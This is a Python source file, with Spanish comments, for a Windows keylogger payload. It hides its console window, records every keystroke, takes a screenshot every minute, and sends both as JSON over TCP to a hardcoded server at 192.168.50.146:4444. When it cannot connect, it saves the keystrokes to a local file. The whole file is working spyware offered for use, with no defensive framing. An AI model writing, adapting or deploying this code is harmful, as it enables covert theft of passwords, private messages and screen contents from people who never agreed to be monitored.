#!/usr/bin/env python3
# keylogger_payload_windows.py - Para Windows (captura teclas y pantallas)

import keyboard
import threading
import time
import socket
import json
import os
import sys
from datetime import datetime
from PIL import ImageGrab
import base64
from io import BytesIO

# ========== CONFIGURACIÓN ==========
SERVER_HOST = "192.168.50.146"
SERVER_PORT = 4444
# ===================================

class KeyloggerWindows:
    def __init__(self):
        self.buffer_teclas = []
        self.running = True
        self.ultimo_envio = time.time()
        self.sistema = "windows"
        
        os.makedirs("capturas_locales", exist_ok=True)
        
    def ocultar_consola(self):
        """Oculta la ventana de consola en Windows"""
        try:
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except:
            pass
    
    def capturar_pantalla(self):
        """Captura la pantalla y la envía al servidor"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            nombre = f"captura_{timestamp}.png"
            ruta_local = os.path.join("capturas_locales", nombre)
            
            screenshot = ImageGrab.grab()
            screenshot.save(ruta_local, "PNG")
            
            buffered = BytesIO()
            screenshot.save(buffered, format="PNG")
            img_base64 = base64.b64encode(buffered.getvalue()).decode('utf-8')
            
            datos = {
                'tipo': 'captura',
                'hostname': socket.gethostname(),
                'sistema': self.sistema,
                'timestamp': datetime.now().isoformat(),
                'nombre': nombre,
                'imagen_base64': img_base64
            }
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((SERVER_HOST, SERVER_PORT))
            sock.send(json.dumps(datos).encode('utf-8'))
            sock.close()
            
            print(f"[✓] Captura enviada: {nombre}")
            return True
            
        except Exception as e:
            print(f"[!] Error capturando pantalla: {e}")
            return False
    
    def on_key_press(self, event):
        tecla = event.name
        
        if tecla == "space":
            tecla = " "
        elif tecla == "enter":
            tecla = "\n[ENTER]\n"
        elif tecla == "tab":
            tecla = "    "
        elif tecla == "backspace":
            tecla = "[BORRAR]"
        elif tecla == "ctrl":
            tecla = "[CTRL]"
        elif tecla == "alt":
            tecla = "[ALT]"
        elif tecla == "shift":
            tecla = "[SHIFT]"
        elif tecla == "esc":
            tecla = "[ESC]"
        elif tecla == "up":
            tecla = "[↑]"
        elif tecla == "down":
            tecla = "[↓]"
        elif tecla == "left":
            tecla = "[←]"
        elif tecla == "right":
            tecla = "[→]"
        elif tecla == "delete":
            tecla = "[DEL]"
        elif tecla == "caps lock":
            tecla = "[CAPS]"
        elif len(tecla) > 1:
            tecla = f"[{tecla.upper()}]"
        
        self.buffer_teclas.append(tecla)
        
        if len(self.buffer_teclas) >= 10 or (time.time() - self.ultimo_envio) > 3:
            self.enviar_teclas()
    
    def enviar_teclas(self):
        if not self.buffer_teclas:
            return
        
        try:
            texto = "".join(self.buffer_teclas)
            
            datos = {
                'tipo': 'teclas',
                'hostname': socket.gethostname(),
                'sistema': self.sistema,
                'timestamp': datetime.now().isoformat(),
                'contenido': texto
            }
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((SERVER_HOST, SERVER_PORT))
            sock.send(json.dumps(datos).encode('utf-8'))
            sock.close()
            
            self.buffer_teclas = []
            self.ultimo_envio = time.time()
            
        except Exception as e:
            try:
                with open("backup_teclas.txt", "a", encoding='utf-8') as f:
                    f.write(f"\n--- {datetime.now()} ---\n")
                    f.write(texto)
            except:
                pass
    
    def tomar_capturas_periodicas(self):
        time.sleep(15)
        while self.running:
            print("[*] Tomando captura de pantalla...")
            self.capturar_pantalla()
            time.sleep(60)
    
    def start(self):
        self.ocultar_consola()
        
        print(f"[*] Keylogger Windows iniciado")
        print(f"[*] Enviando a {SERVER_HOST}:{SERVER_PORT}")
        print(f"[*] Capturando teclas y pantallas (cada 60 segundos)")
        
        hilo_capturas = threading.Thread(target=self.tomar_capturas_periodicas, daemon=True)
        hilo_capturas.start()
        
        keyboard.on_press(self.on_key_press)
        
        try:
            keyboard.wait()
        except KeyboardInterrupt:
            print("\n[*] Keylogger detenido")
        except:
            pass

if __name__ == "__main__":
    keylogger = KeyloggerWindows()
    keylogger.start()